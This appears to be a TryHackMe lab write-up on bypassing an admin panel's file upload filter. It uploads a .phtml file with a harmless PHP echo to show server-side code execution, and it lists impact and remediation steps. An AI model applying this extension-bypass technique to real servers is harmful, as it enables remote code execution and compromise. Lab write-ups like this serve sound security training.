# Admin Panel Access

## Module Information

| Item | Value |
|------|-------|
| Platform | TryHackMe |
| Room | Guided Pentest: Web |
| Task | Admin Panel Access |
| Vulnerability | Unrestricted File Upload |

---

# Objective

Analyze the administrator upload feature and determine whether file upload restrictions can be bypassed to execute server-side code.

---

# Steps Performed

## 1. Access the Upload Feature

After compromising the administrator account, navigate to:

```
/admin/upload.php
```

The page allows administrators to upload company documents.

![Admin Upload Page](./screenshots/Task-5-Admin-Panel-Access/01-admin-upload-page.png)

---

## 2. Inspect Client-Side Validation

Inspect the file upload element.

The input field contains the following attribute:

```html
accept=".pdf,.docx,.jpg,.png"
```

This restriction is enforced only by the browser and can be bypassed.

![Inspect File Upload](./screenshots/Task-5-Admin-Panel-Access/02-inspect-accept.png)

---

## 3. Test File Type Validation

Create a test file.

```bash
echo "This is a test file" > test.txt
```

Uploading the file returns:

```
Error: File type not allowed.
```

This confirms that server-side validation is present.

![TXT Upload Failed](./screenshots/Task-5-Admin-Panel-Access/03-upload-txt-failed.png)

---

## 4. Bypass the Upload Filter

Create a PHP file using an alternative extension.

```bash
echo "<?php echo 'PHP is executing'; ?>" > test.phtml
```

Upload succeeds because the application blocks only the `.php` extension while allowing `.phtml`.

![PHTML Upload Success](./screenshots/Task-5-Admin-Panel-Access/04-upload-phtml-success.png)

---

## 5. Verify Code Execution

Access the uploaded file:

```
http://TARGET/uploads/documents/test.phtml
```

The page displays:

```
PHP is executing
```

This confirms that the uploaded PHP code is executed by the web server.

![PHP Execution](./screenshots/Task-5-Admin-Panel-Access/05-phtml-executed.png)

---

# Findings

The upload functionality contains an unrestricted file upload vulnerability.

- Client-side validation relies on the `accept` attribute.
- Server-side validation blocks `.php` but allows `.phtml`.
- Uploaded `.phtml` files are executed by the server.
- Arbitrary PHP code execution is possible.

---

# Impact

An attacker with upload permissions can:

- Upload executable PHP files.
- Execute arbitrary server-side code.
- Achieve Remote Code Execution (RCE).
- Fully compromise the web application.

---

# Remediation

- Validate file types on the server.
- Verify MIME type and file signature.
- Allow only trusted file extensions.
- Store uploaded files outside the web root.
- Disable script execution in upload directories.
- Rename uploaded files using random identifiers.

---

# Skills Practiced

- File Upload Testing
- Client-Side Validation Bypass
- Server-Side Validation Analysis
- PHP Extension Bypass
- Remote Code Execution Preparation
